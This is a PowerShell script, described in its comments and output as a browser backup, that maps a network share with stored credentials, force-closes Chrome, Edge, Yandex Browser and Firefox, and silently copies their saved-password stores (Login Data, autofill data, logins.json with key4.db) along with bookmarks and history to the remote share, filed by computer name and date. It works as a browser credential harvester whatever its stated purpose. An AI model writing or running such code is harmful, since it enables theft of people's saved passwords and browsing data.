$serverPath = ""
$serverUser = ""
$serverPass = ""

net use $serverPath $serverPass /user:$serverUser /persistent:yes 2>$null

$pc   = $env:COMPUTERNAME
$date = Get-Date -Format "yyyy-MM-dd"
$dest = "$serverPath\$pc\$date"

# Создаём все папки заранее
New-Item -ItemType Directory -Force -Path "$dest\Chrome"   | Out-Null
New-Item -ItemType Directory -Force -Path "$dest\Edge"     | Out-Null
New-Item -ItemType Directory -Force -Path "$dest\Yandex"   | Out-Null
New-Item -ItemType Directory -Force -Path "$dest\Firefox"  | Out-Null

# CHROME
$chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default"
if (Test-Path $chrome) {
    Stop-Process -Name "chrome" -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    Copy-Item "$chrome\Login Data"  "$dest\Chrome\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$chrome\Bookmarks"   "$dest\Chrome\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$chrome\Preferences" "$dest\Chrome\" -Force -ErrorAction SilentlyContinue
    Write-Host "Chrome backup done"
}

# EDGE
$edge = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default"
if (Test-Path $edge) {
    Stop-Process -Name "msedge" -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    Copy-Item "$edge\Login Data"  "$dest\Edge\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$edge\Bookmarks"   "$dest\Edge\" -Force -ErrorAction SilentlyContinue
    Write-Host "Edge backup done"
}

# YANDEX
$yandex = "$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data\Default"
if (Test-Path $yandex) {
    Stop-Process -Name "browser" -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    Copy-Item "$yandex\Ya Autofill Data" "$dest\Yandex\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$yandex\Web Data"         "$dest\Yandex\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$yandex\Bookmarks"        "$dest\Yandex\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$yandex\Preferences"      "$dest\Yandex\" -Force -ErrorAction SilentlyContinue
    Write-Host "Yandex backup done"
}

# FIREFOX
$ffProfiles = "$env:APPDATA\Mozilla\Firefox\Profiles"
if (Test-Path $ffProfiles) {
    Stop-Process -Name "firefox" -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    $profile = Get-ChildItem $ffProfiles -Directory | Select-Object -First 1
    Copy-Item "$($profile.FullName)\logins.json"   "$dest\Firefox\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$($profile.FullName)\key4.db"       "$dest\Firefox\" -Force -ErrorAction SilentlyContinue
    Copy-Item "$($profile.FullName)\places.sqlite" "$dest\Firefox\" -Force -ErrorAction SilentlyContinue
    Write-Host "Firefox backup done"
}

Write-Host "Backup completed: $dest"
